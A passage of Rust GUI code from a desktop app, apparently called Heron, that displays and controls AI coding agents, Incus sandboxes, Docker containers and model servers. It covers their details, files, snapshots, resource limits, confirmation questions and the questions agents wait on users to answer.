
    /// The top of a thing's view: what it is doing, in the heavier weight, and under it each
    /// fact by its name, in a hollow. `words` is what its session says, for an agent.
    fn facts<'a>(&'a self, item: &'a Item, words: Option<&'a omp::Words>, room: f32) -> Element<'a, Message> {
        let doing = self.doing(item);
        let mut block = column![
            look::status(
                format!("{}, {}", what(item), doing.words),
                if doing.at_work { ON_VIEW } else { ON_VIEW_SOFT },
            )
            .wrapping(Wrapping::WordOrGlyph)
        ];
        if let Some((note, is_typed)) = doing.note {
            block = block.push(match is_typed {
                true => typed(note, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph),
                false => fact(note, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph),
            });
        }
        // A value takes what the hollow leaves beside the names.
        let value_room = room - 2.0 * look::HOLLOW_PAD[1] - LABEL - look::S12;
        let plain =
            |words: String| -> Element<'a, Message> { fact(words, ON_VIEW).wrapping(Wrapping::WordOrGlyph).into() };
        let shell = |words: &str| -> Element<'a, Message> {
            container(typed(
                cut(&look::short_path(words), look::fits_typed(value_room)),
                ON_VIEW,
            ))
            .clip(true)
            .into()
        };
        let mut facts: Vec<(&str, Element<'a, Message>)> = vec![("Started by", plain(item.started_by.clone()))];
        match &item.detail {
            Detail::Agent {
                harness,
                folder,
                worker,
                ..
            } => {
                // A program is called by its own name: "Claude Code", not `claude`.
                let program = match harness.as_str() {
                    "antigravity" => "Antigravity".to_owned(),
                    "agy" => "Antigravity CLI".to_owned(),
                    _ => Harness::from_key(harness).map_or_else(|| harness.clone(), |harness| harness.to_string()),
                };
                facts.push(("Program", plain(program)));
                // What its session says it runs on, before what it was told to run on.
                let model = words
                    .and_then(|words| words.model.as_deref())
                    .or(worker.as_ref().and_then(|worker| worker.model.as_deref()));
                facts.push((
                    "Model",
                    match model {
                        Some(model) => shell(model),
                        None => fact("its program's own choice", ON_VIEW_SOFT).into(),
                    },
                ));
                if let Some(folder) = folder {
                    facts.push(("Folder", shell(folder)));
                }
            }
            Detail::Incus {
                project,
                template,
                snapshots,
                ..
            } => {
                facts.push(match template {
                    Some(template) => ("Made from", plain(template.clone())),
                    None => ("Incus project", plain(project.clone())),
                });
                // A sandbox of Heron's shows them in a part of their own, with when each was taken.
                if !snapshots.is_empty() && !matches!(item.ending, Some(Ending::Sandbox { .. })) {
                    facts.push(("Snapshots", plain(snapshots.join(", "))));
                }
            }
            Detail::Docker { image, ports, .. } => {
                facts.push(("Image", shell(image)));
                if !ports.is_empty() {
                    facts.push(("Ports", plain(ports.clone())));
                }
            }
            Detail::Model { .. } => {}
        }
        if item.running {
            let uses = numbers(item, false);
            if !uses.is_empty() {
                facts.push(("Uses", plain(uses.join(", "))));
            }
        }
        let mut named = Column::new();
        for (name, value) in facts {
            named = named.push(
                row![
                    container(fact(name, ON_VIEW_SOFT)).width(LABEL),
                    container(value).width(Fill)
                ]
                .spacing(look::S12),
            );
        }
        look::sunk(block.push(space().height(look::S8)).push(named), Square::Open)
    }

    /// What an agent's session says, while its view watches it: its deeds, and its words.
    fn session_of(&self, item: &Item) -> Option<(&[omp::Deed], &omp::Words)> {
        let Detail::Agent {
            session_file: Some(file),
            ..
        } = &item.detail
        else {
            return None;
        };
        match self.seen.get(&Want::Session {
            session_file: file.clone(),
        }) {
            Some(Seen::Session { deeds, words }) => Some((deeds, words)),
            _ => None,
        }
    }

    /// What an agent did last, newest first: how long ago, with what, and on what.
    fn deeds<'a>(&'a self, deeds: &'a [omp::Deed], room: f32) -> Element<'a, Message> {
        let mut rows = Column::new();
        for deed in deeds.iter().rev().take(SHOWN) {
            let ago = look::span(self.now_secs().saturating_sub(deed.at));
            let ago = if ago.starts_with("under") {
                "now".to_owned()
            } else {
                ago
            };
            let what = look::short_path(&deed.what);
            let room = look::fits_typed(room - 104.0);
            // A changed file's path is cut from its front, so that the file's name shows.
            let what = match deed.tool.as_str() {
                "edit" | "write" | "delete" | "move" => look::cut_start(&what, room),
                _ => cut(&what, room),
            };
            rows = rows.push(row![
                container(fact(ago, ON_VIEW_SOFT)).width(56),
                container(fact(deed.tool.clone(), ON_VIEW_SOFT)).width(48),
                container(typed(what, ON_VIEW)).clip(true)
            ]);
        }
        rows.into()
    }

    /// What can be done to a thing from its view, as words to click, and how the last of it
    /// went.
    fn actions<'a>(&'a self, mut page: Column<'a, Message>, item: &'a Item) -> Column<'a, Message> {
        let mut links: Vec<Element<'a, Message>> = Vec::new();
        if let Detail::Agent { pane: Some(pane), .. } = item.detail {
            links.push(press(
                "Show it in Tern",
                Press::Plain,
                Message::ShowInTern {
                    item: item.id.clone(),
                    pane,
                },
            ));
        }
        if let Detail::Agent {
            worker: Some(worker), ..
        } = &item.detail
            && item.active
        {
            links.push(press(
                "Stop what it is doing",
                Press::Plain,
                Message::Stop(worker.id.clone()),
            ));
        }
        if let Detail::Incus { .. } = item.detail
            && item.running
        {
            links.push(press("Open a shell", Press::Plain, Message::Shell(item.id.clone())));
        }
        // A sandbox of Heron's is stopped, started, paused and resumed by what it is doing now.
        if let Some(Ending::Sandbox { .. }) = item.ending {
            let powers: &[(&str, change::Power)] = match item.now.as_str() {
                _ if item.running => &[("Pause", change::Power::Pause), ("Stop", change::Power::Stop)],
                "frozen" => &[("Resume", change::Power::Resume), ("Stop", change::Power::Stop)],
                "stopped" => &[("Start", change::Power::Start)],
                _ => &[],
            };
            for &(words, power) in powers {
                links.push(press(words, Press::Plain, Message::Power(power)));
            }
        }
        match &item.ending {
            Some(Ending::SystemService { .. }) | None => {}
            Some(ending) => links.push(press(
                match ending {
                    Ending::Sandbox { .. } | Ending::Container { .. } => "Delete it",
                    _ if item.running => "End it",
                    _ => "Clear it away",
                },
                Press::Plain,
                Message::End {
                    item: item.id.clone(),
                    ending: ending.clone(),
                },
            )),
        }
        if !links.is_empty() {
            page = page.push(space().height(look::S16)).push(
                Row::with_children(links)
                    .spacing(BETWEEN)
                    .wrap()
                    .vertical_spacing(BETWEEN),
            );
        }
        if let Some(Ending::SystemService { unit }) = &item.ending {
            page = page
                .push(space().height(look::S16))
                .push(fact(
                    "The system keeps it running; only root can stop it:",
                    ON_VIEW_SOFT,
                ))
                .push(space().height(look::S8))
                .push(look::code(format!("sudo systemctl stop {unit}")));
        }
        if let Some(asking) = item.ending.as_ref().and_then(|ending| self.asks_to_end(item, ending)) {
            page = page.push(asking);
        }
        if let Some(asking) = self.asks_to_stop(item) {
            page = page.push(asking);
        }
        if let Some(words) = self.resting(item) {
            page = page
                .push(space().height(look::S8))
                .push(fact(words, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph));
        }
        if let Some(words) = said(&self.outcome, &item.id) {
            page = page
                .push(space().height(look::S8))
                .push(fact(words, ON_VIEW).wrapping(Wrapping::WordOrGlyph));
        }
        page
    }

    /// The yes or no before `ending` is done, when it waits on one.
    fn asks_to_end<'a>(&'a self, item: &Item, ending: &Ending) -> Option<Element<'a, Message>> {
        let (of, waiting) = self.ending.as_ref()?;
        if *of != item.id || waiting != ending {
            return None;
        }
        let question = match (ending, &item.detail) {
            (Ending::UserService { unit }, _) => {
                format!("Stop your service {unit}? It does not start again until you start it.")
            }
            (Ending::Sandbox { .. }, Detail::Incus { snapshots, .. }) => {
                let lost = match snapshots.len() {
                    0 => String::new(),
                    1 => ", and its snapshot".to_owned(),
                    count => format!(", and its {count} snapshots"),
                };
                format!(
                    "Delete this sandbox? Everything in it is lost{lost}.{}",
                    self.may_be_in_use(item)
                )
            }
            (Ending::Container { id, compose, .. }, _) => {
                // Stopped the usual way, one made with --rm would take its unnamed volumes with
                // it, so it is removed at once instead. Its view reads that from Docker, as the
                // delete does: a paused one counts as running there, not on the wall.
                let at_once = self.docker_limits(id).map(|limits| limits.removes_itself);
                let how = match at_once {
                    Some(false) => "",
                    Some(true) => {
                        " It was made with --rm, so it is stopped at once, with no time to finish what it is \
                         doing: given that time, Docker would delete its unnamed volumes with it."
                    }
                    None => {
                        " If it runs and was made with --rm, it is stopped at once, with no time to finish what \
                         it is doing."
                    }
                };
                let again = compose
                    .as_ref()
                    .map(|project| format!(" The next docker compose up in {project} makes it again."))
                    .unwrap_or_default();
                format!("Delete this container? Only the container goes; its volumes stay.{how}{again}")
            }
            _ if item.ending.as_ref() != Some(ending) => "End this program?".to_owned(),
            (_, Detail::Agent { .. }) => "End this agent? What it did so far stays saved in its session.".to_owned(),
            (_, Detail::Model { .. }) => "End it? The models it holds leave memory.".to_owned(),
            _ => "End it?".to_owned(),
        };
        let yes = match ending {
            Ending::Sandbox { .. } | Ending::Container { .. } => "Yes, delete it",
            _ => "Yes, end it",
        };
        Some(
            column![
                space().height(look::S8),
                fact(question, ON_VIEW).wrapping(Wrapping::WordOrGlyph),
                row![
                    press(yes, Press::Plain, Message::EndNow),
                    press("No", Press::Plain, Message::KeepIt)
                ]
                .spacing(BETWEEN),
            ]
            .spacing(look::S4)
            .into(),
        )
    }

    /// " It was made by …, which may still be using it.", while the agent that made `item` runs.
    fn may_be_in_use(&self, item: &Item) -> String {
        item.owner
            .as_deref()
            .and_then(|owner| self.find(owner))
            .filter(|agent| agent.running)
            .map(|_| format!(" It was made by {}, which may still be using it.", item.started_by))
            .unwrap_or_default()
    }

    /// The yes or no before the sandbox in `item`'s view is stopped, when it waits on one.
    fn asks_to_stop<'a>(&'a self, item: &Item) -> Option<Element<'a, Message>> {
        if self.stopping.as_ref() != Some(&item.id) {
            return None;
        }
        let question = format!(
            "Stop this sandbox? What runs in it is stopped; its files stay, and its time limit runs on. It stays \
             stopped until you start it again, and an agent that calls it is told that you stopped it.{}",
            self.may_be_in_use(item)
        );
        Some(
            column![
                space().height(look::S8),
                fact(question, ON_VIEW).wrapping(Wrapping::WordOrGlyph),
                row![
                    press("Yes, stop it", Press::Plain, Message::StopNow),
                    press("No", Press::Plain, Message::KeepIt)
                ]
                .spacing(BETWEEN),
            ]
            .spacing(look::S4)
            .into(),
        )
    }

    /// What Heron knows of the sandbox of its own in `item`'s view beyond its card, once the
    /// view has read it.
    fn sandbox_facts(&self, item: &Item) -> Option<&view::Sandbox> {
        let Some(Ending::Sandbox { name }) = &item.ending else {
            return None;
        };
        match self.seen.get(&Want::Sandbox { name: name.clone() }) {
            Some(Seen::Sandbox(facts)) => Some(facts),
            _ => None,
        }
    }

    /// Why the sandbox in `item`'s view rests and what wakes it, in words, while it is paused or
    /// Heron stopped it.
    fn resting(&self, item: &Item) -> Option<String> {
        if item.running || !matches!(item.ending, Some(Ending::Sandbox { .. })) {
            return None;
        }
        let rest = self.sandbox_facts(item).and_then(|facts| facts.rest);
        match (item.now.as_str(), rest) {
            ("frozen", _) => Some(
                "Paused: nothing in it runs, and it still holds all its memory. An agent's next call resumes it."
                    .to_owned(),
            ),
            (_, Some(Rest::ByYou)) => Some(
                "Stopped by you. Its files are kept. An agent that calls it is told you stopped it; it stays stopped \
                 until you start it."
                    .to_owned(),
            ),
            (_, Some(Rest::Idle(minutes))) => Some(format!(
                "Stopped after {minutes} idle minutes, to give its memory back to this PC. Its files are kept; an \
                 agent's next call starts it again."
            )),
            (_, None) => None,
        }
    }

    /// The ports a running sandbox of Heron's listens on that this PC can reach, each a link
    /// that opens it in the desktop's browser: yellow words on the view, as rule 11 has them.
    /// Only while there is something to say.
    fn ports_part<'a>(&'a self, page: Column<'a, Message>, item: &'a Item, room: f32) -> Column<'a, Message> {
        let Some(facts) = self.sandbox_facts(item).filter(|_| item.running) else {
            return page;
        };
        let says: Element<'a, Message> = match (&facts.ports, &facts.address) {
            _ if facts.windows => fact("Links to its ports are made for Linux sandboxes only.", ON_VIEW_SOFT)
                .wrapping(Wrapping::WordOrGlyph)
                .into(),
            (Err(why), _) => fact(why.as_str(), ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph).into(),
            (Ok(ports), Some(address)) if !ports.is_empty() => {
                let address_room = room - 120.0;
                let links = ports.iter().map(|port| {
                    let url = format!("http://{address}:{port}");
                    row![
                        link(format!("Open port {port}"), Message::Visit(url.clone())),
                        space().width(Fill),
                        typed(cut(&url, look::fits_typed(address_room)), ON_VIEW_SOFT)
                    ]
                    .align_y(Center)
                    .into()
                });
                Column::with_children(links).spacing(look::S4).into()
            }
            _ => return page,
        };
        page.push(heading("Ports")).push(says)
    }

    /// The folder the Files part of the open sandbox's view shows: the one picked, else the
    /// folder an agent's commands run in, `/root`; on Windows the top of drive C:.
    fn shown_folder(&self, windows: bool) -> String {
        let start = if windows { r"C:\" } else { "/root" };
        self.folder.clone().unwrap_or_else(|| start.to_owned())
    }

    /// What the Files part of the open view reads: the folder it shows and the file open in it.
    /// Only for a sandbox of Heron's that runs, once its view knows whether it runs Windows.
    fn file_wants(&self) -> Vec<Want> {
        let Some(item) = self.open_thing().filter(|item| item.running) else {
            return Vec::new();
        };
        let (Some(Ending::Sandbox { name }), Some(facts)) = (&item.ending, self.sandbox_facts(item)) else {
            return Vec::new();
        };
        let folder = Want::Folder {
            name: name.clone(),
            path: self.shown_folder(facts.windows),
            windows: facts.windows,
        };
        let file = self.file.iter().map(|path| Want::File {
            name: name.clone(),
            path: path.clone(),
        });
        std::iter::once(folder).chain(file).collect()
    }

    /// A running sandbox's files: the folder shown, with "Up"; a row for each of what it holds,
    /// where a click walks into a folder or opens a file; and the file open, read only, with a
    /// button that copies it into Downloads. Nothing in the sandbox is changed from here.
    fn files_part<'a>(&'a self, mut page: Column<'a, Message>, item: &'a Item, room: f32) -> Column<'a, Message> {
        let Some(Ending::Sandbox { name }) = &item.ending else {
            return page;
        };
        page = page.push(heading("Files"));
        if !item.running {
            return page.push(fact("Its files show here while it runs.", ON_VIEW_SOFT));
        }
        let Some(facts) = self.sandbox_facts(item) else {
            return page.push(fact("Reading…", ON_VIEW_SOFT));
        };
        let folder = self.shown_folder(facts.windows);
        let mut top = Row::new().push(
            container(typed(look::cut_start(&folder, look::fits_typed(room - 80.0)), ON_VIEW))
                .width(Fill)
                .clip(true),
        );
        if let Some(up) = above(&folder) {
            top = top.push(press("Up", Press::Plain, Message::Browse(up)));
        }
        let want = Want::Folder {
            name: name.clone(),
            path: folder.clone(),
            windows: facts.windows,
        };
        let listing: Element<'a, Message> = match self.seen.get(&want) {
            Some(Seen::Folder(entries)) if entries.is_empty() => fact("Nothing in it.", ON_VIEW_SOFT).into(),
            Some(Seen::Folder(entries)) => {
                let mut rows = Column::new();
                for entry in entries.iter().take(FILES_SHOWN) {
                    rows = rows.push(self.entry_row(&folder, entry, room));
                }
                if entries.len() > FILES_SHOWN {
                    let more = format!("and {} more", entries.len() - FILES_SHOWN);
                    rows = rows.push(container(fact(more, ON_VIEW_SOFT)).padding([look::S4, look::S8]));
                }
                rows.into()
            }
            Some(Seen::Nothing(why)) => fact(why.as_str(), ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph).into(),
            _ => fact("Reading…", ON_VIEW_SOFT).into(),
        };
        page = page
            .push(top.spacing(BETWEEN).align_y(Center))
            .push(space().height(look::S8))
            .push(look::sunk(listing, Square::Open));
        match &self.file {
            Some(file) => self.file_part(page, item, name, file, room),
            None => page,
        }
    }

    /// One entry of a folder in the Files part: its name, typed, and its size and age; a click
    /// walks into a folder or opens a file.
    fn entry_row<'a>(&self, folder: &str, entry: &'a view::Entry, room: f32) -> Element<'a, Message> {
        let path = inside(folder, &entry.name);
        let age = entry.changed.map(|at| ago(self.now_secs().saturating_sub(at)));
        let about = match (entry.bytes, age) {
            (Some(bytes), Some(age)) => format!("{}, {age}", size(bytes)),
            (Some(bytes), None) => size(bytes),
            (None, Some(age)) => age,
            (None, None) => String::new(),
        };
        let (shown, open) = match entry.folder {
            true => (format!("{}{}", entry.name, separator(folder)), Message::Browse(path)),
            false => (entry.name.clone(), Message::Read(Some(path))),
        };
        // Room for the size and the age beside the name, and the hollow's and the row's padding.
        let name_room = room - 2.0 * look::HOLLOW_PAD[1] - 2.0 * look::S8 - 136.0;
        button(
            row![
                container(typed(cut(&shown, look::fits_typed(name_room)), ON_VIEW))
                    .width(Fill)
                    .clip(true),
                fact(about, ON_VIEW_SOFT)
            ]
            .spacing(look::S12)
            .align_y(Center),
        )
        .padding([look::S4, look::S8])
        .width(Fill)
        .style(look::hollow_entry(Square::Open))
        .on_press(open)
        .into()
    }

    /// The file `file` of the sandbox `sandbox` open in `item`'s view, read only: its name, a
    /// button that copies it into Downloads and one that closes it; its first 64 KB as code.
    fn file_part<'a>(
        &'a self,
        mut page: Column<'a, Message>,
        item: &Item,
        sandbox: &str,
        file: &'a str,
        room: f32,
    ) -> Column<'a, Message> {
        let name = file.rsplit(separator(file)).next().unwrap_or(file);
        // Room beside the two buttons.
        let name_room = room - 238.0;
        page = page.push(space().height(look::S12)).push(
            row![
                container(typed(cut(name, look::fits_typed(name_room)), ON_VIEW))
                    .width(Fill)
                    .clip(true),
                press("Copy to Downloads", Press::Plain, Message::CopyOut(file.to_owned())),
                press("Close", Press::Plain, Message::Read(None)),
            ]
            .spacing(BETWEEN)
            .align_y(Center),
        );
        let want = Want::File {
            name: sandbox.to_owned(),
            path: file.to_owned(),
        };
        let note = |words: &'a str| fact(words, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph);
        page = page.push(space().height(look::S8));
        page = match self.seen.get(&want) {
            Some(Seen::File { text: Some(text), more }) => {
                let page = page.push(look::code(text.as_str()));
                match more {
                    true => page.push(note(
                        "Only its first 64 KB show here. Copy it to Downloads for all of it.",
                    )),
                    false => page,
                }
            }
            Some(Seen::File { text: None, .. }) => page.push(note("It is not text. Copy it to Downloads to open it.")),
            Some(Seen::Nothing(why)) => page.push(note(why.as_str())),
            _ => page.push(note("Reading…")),
        };
        if let Some(words) = said(&self.copied, &item.id) {
            page = page
                .push(space().height(look::S8))
                .push(fact(words, ON_VIEW).wrapping(Wrapping::WordOrGlyph));
        }
        page
    }

    /// A sandbox's snapshots, newest first, each with when it was taken and buttons to restore
    /// or delete it; under them a field for a new one's name and the button that takes it; the
    /// yes or no before a snapshot is restored or deleted, and how the last of it went. Only
    /// Heron's sandboxes: those are the window's to change. `room`: how wide the view's words are.
    fn snapshots_part<'a>(&'a self, mut page: Column<'a, Message>, item: &'a Item, room: f32) -> Column<'a, Message> {
        let Some(Ending::Sandbox { name }) = &item.ending else {
            return page;
        };
        page = page.push(heading("Snapshots"));
        let mut kept = Column::new().spacing(look::S8);
        match self.seen.get(&Want::Snapshots { name: name.clone() }) {
            Some(Seen::Snapshots(snapshots)) if !snapshots.is_empty() => {
                for snapshot in snapshots {
                    kept = kept.push(self.snapshot_row(snapshot, room));
                }
            }
            Some(Seen::Snapshots(_)) => {
                kept = kept.push(
                    fact(
                        "None yet. A snapshot keeps the sandbox as it is now, so that it can go back to it.",
                        ON_VIEW_SOFT,
                    )
                    .wrapping(Wrapping::WordOrGlyph),
                );
            }
            Some(Seen::Nothing(why)) => {
                kept = kept.push(fact(why.as_str(), ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph));
            }
            _ => {}
        }
        let take = Message::Snapshot(change::Snapshot::Take(self.snapshot_name.clone()));
        let field = text_input("Its name, like before-update", &self.snapshot_name)
            .on_input(Message::SnapshotName)
            .on_submit(take.clone())
            .padding(FIELD_PAD)
            .size(look::SMALL)
            .style(look::field);
        page = page.push(kept).push(space().height(look::S12)).push(
            row![field, press("Take a snapshot", Press::Plain, take)]
                .spacing(BETWEEN)
                .align_y(Center),
        );
        if let Some(asking) = self.asks_about_snapshot(item) {
            page = page.push(asking);
        }
        if let Some(words) = said(&self.snapshotted, &item.id) {
            page = page
                .push(space().height(look::S8))
                .push(fact(words, ON_VIEW).wrapping(Wrapping::WordOrGlyph));
        }
        page
    }

    /// One snapshot in a hollow of its own: its name, when it was taken, and what can be done
    /// with it.
    fn snapshot_row<'a>(&self, snapshot: &'a heron_core::incus::Snapshot, room: f32) -> Element<'a, Message> {
        // Room for the two buttons beside the name: their words, their padding, the gaps.
        let words_room = room - 2.0 * look::HOLLOW_PAD[1] - 192.0;
        let named = name(cut(&snapshot.name, look::fits(words_room, look::BODY)), ON_VIEW);
        let deeds = row![
            press(
                "Restore",
                Press::Plain,
                Message::Snapshot(change::Snapshot::Restore(snapshot.name.clone()))
            ),
            press(
                "Delete",
                Press::Plain,
                Message::Snapshot(change::Snapshot::Delete(snapshot.name.clone()))
            ),
        ]
        .spacing(BETWEEN);
        look::sunk(
            row![
                column![
                    container(named).clip(true),
                    fact(format!("taken {}", self.taken(snapshot)), ON_VIEW_SOFT)
                ]
                .width(Fill),
                deeds
            ]
            .spacing(look::S12)
            .align_y(Center),
            Square::Open,
        )
    }

    /// When `snapshot` was taken, in words: "12 min ago".
    fn taken(&self, snapshot: &heron_core::incus::Snapshot) -> String {
        match snapshot.taken() {
            Some(at) => ago(self.now_secs().saturating_sub(at)),
            None => "at a time Incus does not say".to_owned(),
        }
    }

    /// The yes or no before a snapshot of `item` is restored or deleted, when it waits on one.
    fn asks_about_snapshot<'a>(&'a self, item: &Item) -> Option<Element<'a, Message>> {
        let (of, deed) = self.snapshotting.as_ref()?;
        let Some(Ending::Sandbox { name: sandbox }) = &item.ending else {
            return None;
        };
        if *of != item.id {
            return None;
        }
        // When it was taken, once the view has read it: "12 min ago".
        let taken = |name: &str| match self.seen.get(&Want::Snapshots { name: sandbox.clone() }) {
            Some(Seen::Snapshots(snapshots)) => snapshots
                .iter()
                .find(|snapshot| snapshot.name == name)
                .map(|snapshot| self.taken(snapshot)),
            _ => None,
        };
        let user = self.may_be_in_use(item);
        let (question, yes) = match deed {
            change::Snapshot::Restore(name) => (
                format!(
                    "Restore {name}? Everything done in it since it was taken{} is lost, and what runs in it is \
                     stopped. What it may use goes back to what it was then; its time limit stays as it is.{user}",
                    taken(name).map(|ago| format!(", {ago},")).unwrap_or_default()
                ),
                "Yes, restore it",
            ),
            change::Snapshot::Delete(name) => (
                format!(
                    "Delete the snapshot {name}{}? The sandbox can no longer go back to it.{user}",
                    taken(name).map(|ago| format!(", taken {ago}")).unwrap_or_default()
                ),
                "Yes, delete it",
            ),
            change::Snapshot::Take(_) => return None,
        };
        Some(
            column![
                space().height(look::S8),
                fact(question, ON_VIEW).wrapping(Wrapping::WordOrGlyph),
                row![
                    press(yes, Press::Plain, Message::SnapshotNow),
                    press("No", Press::Plain, Message::KeepIt)
                ]
                .spacing(BETWEEN),
            ]
            .spacing(look::S4)
            .into(),
        )
    }

    /// What a sandbox or a Docker container may use, as fields to change it, and the yes or no
    /// before a change is made. Only Heron's sandboxes and Docker containers: those are the
    /// window's to change. A field shows what the thing has now until something is typed in it.
    fn limits_part<'a>(&'a self, mut page: Column<'a, Message>, item: &'a Item) -> Column<'a, Message> {
        let label = |words: &'a str| container(fact(words, ON_VIEW_SOFT)).width(LABEL);
        // `empty`: what an empty field shows, which is what it means for that limit.
        let field = |limit: Limit, words: &'a str, now: String, unit: &'a str, empty: &'a str| {
            let value = self.typed_limits.get(&limit).cloned().unwrap_or(now);
            row![
                label(words),
                text_input(empty, &value)
                    .on_input(move |typed| Message::Limit(limit, typed))
                    .on_submit(Message::Change)
                    .padding(FIELD_PAD)
                    .size(look::SMALL)
                    .width(look::S16 * 5.0)
                    .style(look::field),
                fact(unit, ON_VIEW_SOFT),
            ]
            .spacing(look::S12)
            .align_y(Center)
        };
        let number = |value: Option<u64>| value.map(|value| value.to_string()).unwrap_or_default();
        let mut fields = Column::new().spacing(look::S8);
        match (&item.ending, &item.detail) {
            (Some(Ending::Sandbox { .. }), Detail::Incus { limits, .. }) => {
                let minutes_left = number(self.minutes_left(item));
                fields = fields
                    .push(field(
                        Limit::Cpus,
                        "Processors",
                        number(limits.cpus.map(u64::from)),
                        "",
                        "",
                    ))
                    .push(field(
                        Limit::Memory,
                        "Memory",
                        limits.memory_mib.map(change::gb).unwrap_or_default(),
                        "GB",
                        "",
                    ))
                    .push(field(
                        Limit::Disk,
                        "Disk",
                        number(limits.disk_gib),
                        "GB, it can only grow",
                        "",
                    ))
                    .push(field(Limit::Minutes, "Time left", minutes_left, "minutes", ""));
            }
            (Some(Ending::Container { id, .. }), Detail::Docker { .. }) => {
                // Until its view has read them, there is nothing to show them against.
                let Some(now) = self.docker_limits(id) else {
                    return page;
                };
                let cpus = now.cpus.map(|cpus| cpus.to_string()).unwrap_or_default();
                let memory = now.memory_mib.map(change::gb).unwrap_or_default();
                let picked = self.typed_limits.get(&Limit::Restart).unwrap_or(&now.restart);
                let chosen = change::RESTART.into_iter().find(|policy| policy == picked);
                let restart = pick_list(change::RESTART, chosen, |policy: &str| {
                    Message::Limit(Limit::Restart, policy.to_owned())
                })
                .padding(FIELD_PAD)
                .text_size(look::SMALL)
                .font(look::DEFAULT_FONT)
                .width(look::S32 * 5.0)
                .style(look::list)
                .menu_style(look::menu);
                fields = fields
                    .push(field(Limit::Cpus, "Processors", cpus, "", "no limit"))
                    .push(field(Limit::Memory, "Memory", memory, "GB", "no limit"))
                    .push(row![label("Restart"), restart].spacing(look::S12).align_y(Center));
            }
            _ => return page,
        }
        page = page.push(heading("What it may use"));
        page = page.push(fields).push(space().height(look::S12)).push(press(
            "Save changes",
            Press::Plain,
            Message::Change,
        ));
        // A change asked about for a container that compose has since made again is not asked
        // about the new one: that has a new id.
        if let Some((of, edit)) = &self.changing
            && *of == item.id
            && match (edit, &item.ending) {
                (Edit::Container { id, .. }, Some(Ending::Container { id: now, .. })) => id == now,
                _ => true,
            }
        {
            page = page.push(
                column![
                    space().height(look::S8),
                    fact(self.change_question(item, edit), ON_VIEW).wrapping(Wrapping::WordOrGlyph),
                    row![
                        press("Yes, change it", Press::Plain, Message::ChangeNow),
                        press("No", Press::Plain, Message::KeepIt)
                    ]
                    .spacing(BETWEEN),
                ]
                .spacing(look::S4),
            );
        }
        if let Some(words) = said(&self.changed, &item.id) {
            page = page
                .push(space().height(look::S8))
                .push(fact(words, ON_VIEW).wrapping(Wrapping::WordOrGlyph));
        }
        page
    }

    /// The question before `edit` is made to `item`: what it becomes, and what a restart, a
    /// snapshot or `docker compose` has to do with it.
    fn change_question(&self, item: &Item, edit: &Edit) -> String {
        let mut question = format!("Change it to {}?", change::words(edit));
        match (edit, &item.detail, &item.ending) {
            (Edit::Sandbox { change, .. }, Detail::Incus { limits, snapshots, .. }, _) => {
                if item.isolation == Isolation::Vm {
                    if change.cpus.zip(limits.cpus).is_some_and(|(asked, now)| asked > now) {
                        question.push_str(" A virtual machine takes on added processors only after a restart.");
                    }
                    if change.disk_gib.is_some() {
                        question.push_str(" Its own file system grows into the larger disk after a restart.");
                    }
                }
                let limits_changed = change.cpus.is_some() || change.memory_mib.is_some() || change.disk_gib.is_some();
                if limits_changed && !snapshots.is_empty() {
                    question.push_str(" Restoring one of its snapshots brings its old limits back.");
                }
            }
            (Edit::Container { .. }, _, Some(Ending::Container { compose, .. })) => {
                question.push_str(" It takes effect at once.");
                if let Some(project) = compose {
                    question.push_str(&format!(
                        " The next docker compose up in {project} may make the container again from its file, without this change."
                    ));
                }
            }
            _ => {}
        }
        question
    }

    /// One question an agent waits on an answer to. An agent in a terminal takes the answer
    /// only there, so its question is only shown; one Heron started is answered here.
    fn asked<'a>(
        &'a self,
        mut page: Column<'a, Message>,
        item: &'a Item,
        ask: &'a Ask,
        pane: Option<u64>,
    ) -> Column<'a, Message> {
        let key = ask_key(item, ask);
        page = page.push(heading("It asks you"));
        if self.sent.contains(&key) {
            return page.push(fact("Your answer is on its way.", ON_VIEW_SOFT));
        }
        let wrapped = |words: String, tone| fact(words, tone).wrapping(Wrapping::WordOrGlyph);
        if ask.id.is_none() {
            if let Some((form, _)) = self.forms.get(&key) {
                let mut lines = Column::new();
                for (depth, line) in form.lines() {
                    let tone = if depth == 0 { ON_VIEW } else { ON_VIEW_SOFT };
                    lines =
                        lines.push(container(wrapped(line, tone)).padding(Padding::ZERO.left(12.0 * f32::from(depth))));
                }
                page = page.push(look::sunk(lines, Square::Open));
            } else if !matches!(ask.prompt, Prompt::Form { .. }) {
                // A question it asks in its own terminal, in a few words: what Claude Code
                // waits for, or the title of a pick.
                page = page.push(look::sunk(wrapped(self.headline(item, ask), ON_VIEW), Square::Open));
            }
            page = page.push(space().height(look::S12));
            return page.push(match pane {
                Some(pane) => press(
                    "Answer it in Tern",
                    Press::Go,
                    Message::ShowInTern {
                        item: item.id.clone(),
                        pane,
                    },
                ),
                None => {
                    let place = match item.started_by.as_str() {
                        "a terminal" => "Answer it in its terminal.".to_owned(),
                        started => format!("Answer it in {started}."),
                    };
                    fact(place, ON_VIEW_SOFT).into()
                }
            });
        }
        let reply = |pairs: Value| pairs.as_object().cloned();
        let answer_or_not = |key: &String| {
            row![
                press(
                    "Answer",
                    Press::Go,
                    Message::Answer {
                        key: key.clone(),
                        reply: None
                    }
                ),
                press("Do not answer", Press::Plain, Message::Decline(key.clone())),
            ]
            .spacing(BETWEEN)
        };
        match &ask.prompt {
            Prompt::Rule { .. } => page = self.rule_question(page, &key, ask),
            Prompt::Form { .. } => {
                if let Some((form, Some(answers))) = self.forms.get(&key) {
                    let changes = key.clone();
                    page = page
                        .push(form::view(form, answers).map(move |change| Message::Answering(changes.clone(), change)))
                        .push(space().height(look::S16));
                    // A form too long to read only says so: there is nothing to answer.
                    page = page.push(match (form.too_long(), answers.checking()) {
                        (true, _) => press("Do not answer", Press::Plain, Message::Decline(key.clone())),
                        (false, true) => row![
                            fact("Checking the answers…", ON_VIEW_SOFT),
                            press("Do not answer", Press::Plain, Message::Decline(key.clone())),
                        ]
                        .spacing(BETWEEN)
                        .align_y(Center)
                        .into(),
                        (false, false) => answer_or_not(&key).into(),
                    });
                }
            }
            Prompt::Pick { title, options } => {
                page = page
                    .push(look::sunk(
                        look::ordered_fact(title.as_str(), ON_VIEW).wrapping(Wrapping::WordOrGlyph),
